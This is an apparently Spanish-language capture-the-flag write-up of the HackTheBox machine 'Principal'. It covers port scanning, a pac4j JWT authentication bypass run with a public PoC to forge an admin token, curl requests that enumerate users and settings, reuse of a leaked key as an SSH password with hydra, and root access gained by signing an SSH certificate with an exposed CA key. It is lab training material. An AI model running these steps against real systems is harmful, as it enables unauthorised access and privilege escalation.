---
hidden: true
icon: linux
---

# Principal HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/principal" %}

{% hint style="warning" %}
**ySkills:**

*
{% endhint %}

## Reconnaissance

espace de travail

<figure><img src="../../../.gitbook/assets/image (1743).png" alt=""><figcaption></figcaption></figure>

scan nmap

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.244.220 -oG allPorts
```
{% endcode %}

puerto 22 y 8080

<figure><img src="../../../.gitbook/assets/image (1744).png" alt=""><figcaption></figcaption></figure>

scan puerto nmap

{% code overflow="wrap" %}
```bash
nmap -sCV -p22,8080 10.129.244.220 -oN targeted
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1745).png" alt=""><figcaption></figcaption></figure>

puerto 8080&#x20;

<figure><img src="../../../.gitbook/assets/image (1746).png" alt=""><figcaption></figcaption></figure>

vemos que tiene pac4j de version 1.2.0

<figure><img src="../../../.gitbook/assets/image (1757).png" alt=""><figcaption></figcaption></figure>

vemos que esta version es vuon a Authentication Bypass via JWE-Wrapped PlainJWT con esta CVE CVE-2026-29000

{% embed url="https://github.com/advisories/GHSA-pm7g-w2cf-q238" %}

<figure><img src="../../../.gitbook/assets/image (1758).png" alt=""><figcaption></figcaption></figure>

vamos a hacer fuzzing&#x20;

{% code overflow="wrap" %}
```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.244.220:8080/ -t 100     
```
{% endcode %}

y vemos que hay la pagina dashboard que nos podemos conectar sin cookie

<figure><img src="../../../.gitbook/assets/image (1759).png" alt=""><figcaption></figcaption></figure>

si nos conectamos por detras se envia un  GET a api/auth/jwks que nos genra una public key&#x20;

{% code overflow="wrap" %}
```json
{
  "keys": [
    {
      "kty": "RSA",
      "e": "AQAB",
      "kid": "enc-key-1",
      "n": "lTh54vtBS1NAWrxAFU1NEZdrVxPeSMhHZ5NpZX-WtBsdWtJRaeeG61iNgYsFUXE9j2MAqmekpnyapD6A9dfSANhSgCF60uAZhnpIkFQVKEZday6ZIxoHpuP9zh2c3a7JrknrTbCPKzX39T6IK8pydccUvRl9zT4E_i6gtoVCUKixFVHnCvBpWJtmn4h3PCPCIOXtbZHAP3Nw7ncbXXNsrO3zmWXl-GQPuXu5-Uoi6mBQbmm0Z0SC07MCEZdFwoqQFC1E6OMN2G-KRwmuf661-uP9kPSXW8l4FutRpk6-LZW5C7gwihAiWyhZLQpjReRuhnUvLbG7I_m2PV0bWWy-Fw"
    }
  ]
}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1760).png" alt=""><figcaption></figcaption></figure>

vamos a usar esta public key para hacer un jwt valido&#x20;

{% embed url="https://codeant.ai/security-research/pac4j-jwt-authentication-bypass-public-key" %}

y vamos a usar este poc

{% embed url="https://github.com/alihussainzada/CVE-2026-29000-Python-PoC-pac4j-JWT-AuthenticationBypass-Poc" %}

y lo executamos&#x20;

{% code overflow="wrap" %}
```bash
python3 poc.py \
--jwks http://10.129.244.220:8080/api/auth/jwks \
--user admin \
--role ROLE_ADMIN
```
{% endcode %}

y me jenera este api token&#x20;

{% code overflow="wrap" %}
```bash
Authorization: Bearer eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMTI4R0NNIiwgImN0eSI6ICJKV1QiLCAia2lkIjogImVuYy1rZXktMSJ9.lJCT27onAw65CfXLmP267X9J_qfpRo2UIvYuncCTHtr-8AWtU8-o9sWrnKastoEdX_8Bo9st4hyu7X5QmsMVHWNm0OAfY1pSZHVBaHKz-QaO5BVLS9jqtVhj-1ijwJMK-XzHhgob4VBt7vdx-Cb2yX3oSlowXBXlYKC7TtjrRe51kLbDPh-O8e-aGVzRImyYjwuVL_Vl7-8B8JxllT-WpFeeggqDJF5e-PcCwdOpEuT5j145mmk0CApINBizadrNdH8RHWcDWXBIZDIU6kgW_jkbl0Bv1LfyhUhH-fCINu3HSz6rXl4dvvJyBsR0fpome4ohwBKU4maAiHv7cKTQMw.MHmcP7rXK251tLqi.Ps5Mgwb01hZw9xloF6RDD4ZQ_pm1LzJzdu7IHaQRpOzmcv5Ft2cQ6o7x1P_Y8bkln1SW7uFIZx-XdLOfrV8kt7YGtIQfYBdqZUKrNvrUSxpJU35Yhthpje2WDA5n5sNIi2rPhVvjA0yrT__8kM2mpG2r-5NiTZuGjzft0c57s26F8NAkZBaTUZhe9zj6_X4yKexHd4KpGsOHLWEaB4Ble-w2Vh8Jnma7hQ6wmcxEtp4s0Mr5qA.80TebO2ixei-OFdj7zV7ww
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1761).png" alt=""><figcaption></figcaption></figure>

en el fichero /static/js/app.js podemos ver las rutas expuertas de la api&#x20;

{% code overflow="wrap" %}
```bash
const API_BASE = '';
const JWKS_ENDPOINT = '/api/auth/jwks';
const AUTH_ENDPOINT = '/api/auth/login';
const DASHBOARD_ENDPOINT = '/api/dashboard';
const USERS_ENDPOINT = '/api/users';
const SETTINGS_ENDPOINT = '/api/settings';
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1762).png" alt=""><figcaption></figcaption></figure>

si enumeramos los users&#x20;

{% code overflow="wrap" %}
```http
curl --path-as-is -i -s -k -X $'GET' \
    -H $'Host: 10.129.244.220:8080' -H $'Authorization: Bearer eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMTI4R0NNIiwgImN0eSI6ICJKV1QiLCAia2lkIjogImVuYy1rZXktMSJ9.lJCT27onAw65CfXLmP267X9J_qfpRo2UIvYuncCTHtr-8AWtU8-o9sWrnKastoEdX_8Bo9st4hyu7X5QmsMVHWNm0OAfY1pSZHVBaHKz-QaO5BVLS9jqtVhj-1ijwJMK-XzHhgob4VBt7vdx-Cb2yX3oSlowXBXlYKC7TtjrRe51kLbDPh-O8e-aGVzRImyYjwuVL_Vl7-8B8JxllT-WpFeeggqDJF5e-PcCwdOpEuT5j145mmk0CApINBizadrNdH8RHWcDWXBIZDIU6kgW_jkbl0Bv1LfyhUhH-fCINu3HSz6rXl4dvvJyBsR0fpome4ohwBKU4maAiHv7cKTQMw.MHmcP7rXK251tLqi.Ps5Mgwb01hZw9xloF6RDD4ZQ_pm1LzJzdu7IHaQRpOzmcv5Ft2cQ6o7x1P_Y8bkln1SW7uFIZx-XdLOfrV8kt7YGtIQfYBdqZUKrNvrUSxpJU35Yhthpje2WDA5n5sNIi2rPhVvjA0yrT__8kM2mpG2r-5NiTZuGjzft0c57s26F8NAkZBaTUZhe9zj6_X4yKexHd4KpGsOHLWEaB4Ble-w2Vh8Jnma7hQ6wmcxEtp4s0Mr5qA.80TebO2ixei-OFdj7zV7ww' -H $'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:157.0) Gecko/20100101 Firefox/157.0' -H $'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' -H $'Accept-Language: en-US,en;q=0.9' -H $'Accept-Encoding: gzip, deflate, br' -H $'Sec-GPC: 1' -H $'Connection: keep-alive' -H $'Upgrade-Insecure-Requests: 1' -H $'Priority: u=0, i' \
    $'http://10.129.244.220:8080/api/users'
```
{% endcode %}

podemos enuemerar usuarios&#x20;

<figure><img src="../../../.gitbook/assets/image (1763).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```json
echo '{"users":[{"email":"s.chen@principal-corp.local","username":"admin","note":"","role":"ROLE_ADMIN","active":true,"lastLogin":"2025-12-28T09:15:00Z","id":1,"department":"IT Security","displayName":"Sarah Chen"},{"email":"svc-deploy@principal-corp.local","username":"svc-deploy","note":"Service account for automated deployments via SSH certificate auth.","role":"deployer","active":true,"lastLogin":"2025-12-28T14:32:00Z","id":2,"department":"DevOps","displayName":"Deploy Service"},{"email":"j.thompson@principal-corp.local","username":"jthompson","note":"Team lead - backend services","role":"ROLE_USER","active":true,"lastLogin":"2025-12-27T16:45:00Z","id":3,"department":"Engineering","displayName":"James Thompson"},{"email":"a.morales@principal-corp.local","username":"amorales","note":"Frontend developer","role":"ROLE_USER","active":true,"lastLogin":"2025-12-28T08:20:00Z","id":4,"department":"Engineering","displayName":"Ana Morales"},{"email":"b.wright@principal-corp.local","username":"bwright","note":"Operations manager","role":"ROLE_MANAGER","active":true,"lastLogin":"2025-12-26T11:30:00Z","id":5,"department":"Operations","displayName":"Benjamin Wright"},{"email":"k.kumar@principal-corp.local","username":"kkumar","note":"Security analyst - on leave until Jan 6","role":"ROLE_ADMIN","active":false,"lastLogin":"2025-12-20T10:00:00Z","id":6,"department":"IT Security","displayName":"Kavitha Kumar"},{"email":"m.wilson@principal-corp.local","username":"mwilson","note":"QA engineer","role":"ROLE_USER","active":true,"lastLogin":"2025-12-28T13:10:00Z","id":7,"department":"QA","displayName":"Marcus Wilson"},{"email":"l.zhang@principal-corp.local","username":"lzhang","note":"Engineering director","role":"ROLE_MANAGER","active":true,"lastLogin":"2025-12-28T07:55:00Z","id":8,"department":"Engineering","displayName":"Lisa Zhang"}],"total":8}' | jq | grep username
```
{% endcode %}

> admin\
> svc-deploy\
> jthompson\
> amorales\
> bwright\
> kkumar\
> mwilson\
> lzhang

<figure><img src="../../../.gitbook/assets/image (1764).png" alt=""><figcaption></figcaption></figure>

y aqui podemos enumerar las settings&#x20;

{% code overflow="wrap" %}
```bash
curl --path-as-is -i -s -k -X $'GET' \
    -H $'Host: 10.129.244.220:8080' -H $'Authorization: Bearer eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMTI4R0NNIiwgImN0eSI6ICJKV1QiLCAia2lkIjogImVuYy1rZXktMSJ9.lJCT27onAw65CfXLmP267X9J_qfpRo2UIvYuncCTHtr-8AWtU8-o9sWrnKastoEdX_8Bo9st4hyu7X5QmsMVHWNm0OAfY1pSZHVBaHKz-QaO5BVLS9jqtVhj-1ijwJMK-XzHhgob4VBt7vdx-Cb2yX3oSlowXBXlYKC7TtjrRe51kLbDPh-O8e-aGVzRImyYjwuVL_Vl7-8B8JxllT-WpFeeggqDJF5e-PcCwdOpEuT5j145mmk0CApINBizadrNdH8RHWcDWXBIZDIU6kgW_jkbl0Bv1LfyhUhH-fCINu3HSz6rXl4dvvJyBsR0fpome4ohwBKU4maAiHv7cKTQMw.MHmcP7rXK251tLqi.Ps5Mgwb01hZw9xloF6RDD4ZQ_pm1LzJzdu7IHaQRpOzmcv5Ft2cQ6o7x1P_Y8bkln1SW7uFIZx-XdLOfrV8kt7YGtIQfYBdqZUKrNvrUSxpJU35Yhthpje2WDA5n5sNIi2rPhVvjA0yrT__8kM2mpG2r-5NiTZuGjzft0c57s26F8NAkZBaTUZhe9zj6_X4yKexHd4KpGsOHLWEaB4Ble-w2Vh8Jnma7hQ6wmcxEtp4s0Mr5qA.80TebO2ixei-OFdj7zV7ww' -H $'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:157.0) Gecko/20100101 Firefox/157.0' -H $'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' -H $'Accept-Language: en-US,en;q=0.9' -H $'Accept-Encoding: gzip, deflate, br' -H $'Sec-GPC: 1' -H $'Connection: keep-alive' -H $'Upgrade-Insecure-Requests: 1' -H $'Priority: u=0, i' \
    $'http://10.129.244.220:8080/api/settings'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1765).png" alt=""><figcaption></figcaption></figure>

y lo convertimos a jq

{% code overflow="wrap" %}
```bash
echo '{"system":{"applicationName":"Principal Internal Platform","javaVersion":"21.0.10","serverType":"Jetty 12.x (Embedded)","environment":"production","version":"1.2.0"},"security":{"authFramework":"pac4j-jwt","authFrameworkVersion":"6.0.3","jwtAlgorithm":"RS256","jweAlgorithm":"RSA-OAEP-256","jweEncryption":"A128GCM","encryptionKey":"D3pl0y_$$H_Now42!","tokenExpiry":"3600s","sessionManagement":"stateless"},"integrations":[{"status":"connected","lastSync":"2025-12-28T12:00:00Z","name":"GitLab CI/CD"},{"status":"connected","lastSync":"2025-12-28T14:00:00Z","name":"Vault"},{"status":"connected","lastSync":"2025-12-28T14:30:00Z","name":"Prometheus"}],"infrastructure":{"sshCaPath":"/opt/principal/ssh/","notes":"SSH certificate auth configured for automation - see /opt/principal/ssh/ for CA config.","database":"H2 (embedded)","sshCertAuth":"enabled"}}' | jq
```
{% endcode %}

y vemos una contra en encryption key

* D3pl0y\_\$$H\_Now42!

<figure><img src="../../../.gitbook/assets/image (1766).png" alt=""><figcaption></figcaption></figure>

y hacmeos brute force

{% code overflow="wrap" %}
```bash
hydra -L users.txt -p 'D3pl0y_$$H_Now42!' ssh://10.129.244.220
```
{% endcode %}

y m e encutra que el usuario svc deploy tiene esta contraseña&#x20;

<figure><img src="../../../.gitbook/assets/image (1767).png" alt=""><figcaption></figcaption></figure>

cat user.txt

<figure><img src="../../../.gitbook/assets/image (1768).png" alt=""><figcaption></figcaption></figure>

### Privilege esclaation

vemos que nuestro usaurio aparitene a deployers

{% code overflow="wrap" %}
```bash
id
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1769).png" alt=""><figcaption></figcaption></figure>

vamos a buscar que puede hacer esto grupo&#x20;

{% code overflow="wrap" %}
```bash
find / -group deployers 2>/dev/null
```
{% endcode %}

tienes accepo a todo esto&#x20;

> /etc/ssh/sshd\_config.d/60-principal.conf\
> /opt/principal/ssh\
> /opt/principal/ssh/README.txt\
> /opt/principal/ssh/ca

<figure><img src="../../../.gitbook/assets/image (1770).png" alt=""><figcaption></figcaption></figure>

si leemos esta config /etc/ssh/sshd\_config.d/60-principal.conf pone lo siguiente&#x20;

{% code overflow="wrap" %}
```bash
# Principal machine SSH configuration
PubkeyAuthentication yes
PasswordAuthentication yes
PermitRootLogin prohibit-password
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```
{% endcode %}

y vemos que rootse puede contar solo con key y tenemos la key ca.pub

<figure><img src="../../../.gitbook/assets/image (1771).png" alt=""><figcaption></figcaption></figure>

vamos a crear una llave para **Generate a Temporary Keypair:**\
The user generates a standard SSH keypair on their local or target machine:

{% code overflow="wrap" %}
```bash
ssh-keygen -t rsa -b 4096 -f /tmp/id_rsa -N ""
```
{% endcode %}

vamos a firmar como si fuera para el usuario root

Sign the Key for Root Access:\
Using the exposed CA private key, a certificate is generated. The -I flag defines the key identity, the -n flag specifies the valid principals (usernames), and the execution signs the public key:bash

{% code overflow="wrap" %}
```bash
ssh-keygen -s /opt/principal/ssh/ca -I "Exploit" -n root /tmp/id_rsa.pub
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1772).png" alt=""><figcaption></figcaption></figure>

y me conecto como root

{% code overflow="wrap" %}
```bash
ssh -i /tmp/id_rsa -i /tmp/id_rsa-cert.pub root@localhost

whoami
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1773).png" alt=""><figcaption></figcaption></figure>

flag root.txt

<figure><img src="../../../.gitbook/assets/image (1774).png" alt=""><figcaption></figcaption></figure>
